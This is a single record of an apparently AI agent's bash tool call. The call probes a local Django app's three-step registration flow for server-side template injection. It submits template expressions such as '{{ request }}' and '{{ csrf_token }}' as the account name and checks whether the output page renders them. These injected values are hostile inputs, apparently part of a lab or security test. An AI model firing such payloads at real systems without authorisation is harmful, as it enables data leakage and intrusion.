# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 B=http://127.0.0.1:32965\nflow() {\n NAME=\"$1\"; TAG=\"$2\"; J=/tmp/v_$TAG.txt; rm -f $J\n H1=$(curl -s -c $J $B/accounts/register/step1/); T1=$(echo \"$H1\" | grep -o 'name=\"csrfmiddlewaretoken\" value=\"[^\"]*' | sed 's/.*value=\"//')\n S1=$(curl -s -o /dev/null -w '%{http_code}' -b $J -c $J -X POST $B/accounts/register/step1/ --data-urlencode \"csrfmiddlewaretoken=$T1\" --data-urlencode \"name=$NAME\" --data-urlencode 'password=Passw0rd12345')\n if [ \"$S1\" != \"302\" ]; then echo \"[$TAG] $NAME =\u003e FORM_REJECT($S1)\"; return; fi\n H2=$(curl -s -b $J -c $J $B/accounts/register/step2/); T2=$(echo \"$H2\" | grep -o 'name=\"csrfmiddlewaretoken\" value=\"[^\"]*' | sed 's/.*value=\"//')\n curl -s -o /dev/null -b $J -c $J -X POST $B/accounts/register/step2/ --data-urlencode \"csrfmiddlewaretoken=$T2\" --data-urlencode 'email=c@example.com'\n S3=$(curl -s -o /tmp/vv_$TAG.html -w '%{http_code}' -b $J -c $J $B/accounts/register/step3/)\n LINE=$(grep -o 'alert(\"Hello.*' /tmp/vv_$TAG.html | head -1 | cut -c1-300)\n echo \"[$TAG] $NAME =\u003e s3=$S3 :: $LINE\"\n}\nflow '{{ request }}' r1\nflow '{{ user }}' r2\nflow '{{ STATIC_URL }}' r3\nflow '{{ LANGUAGE_CODE }}' r4\nflow '{{ csrf_token }}' r5\nflow '{{ user.email }}' r6\nflow '{{ user.username }}' r7\nflow '{{ user.name }}' r8\nflow '{{ MEDIA_URL }}' r9","timeout":120},"identifier":"django_context_probe"}
```

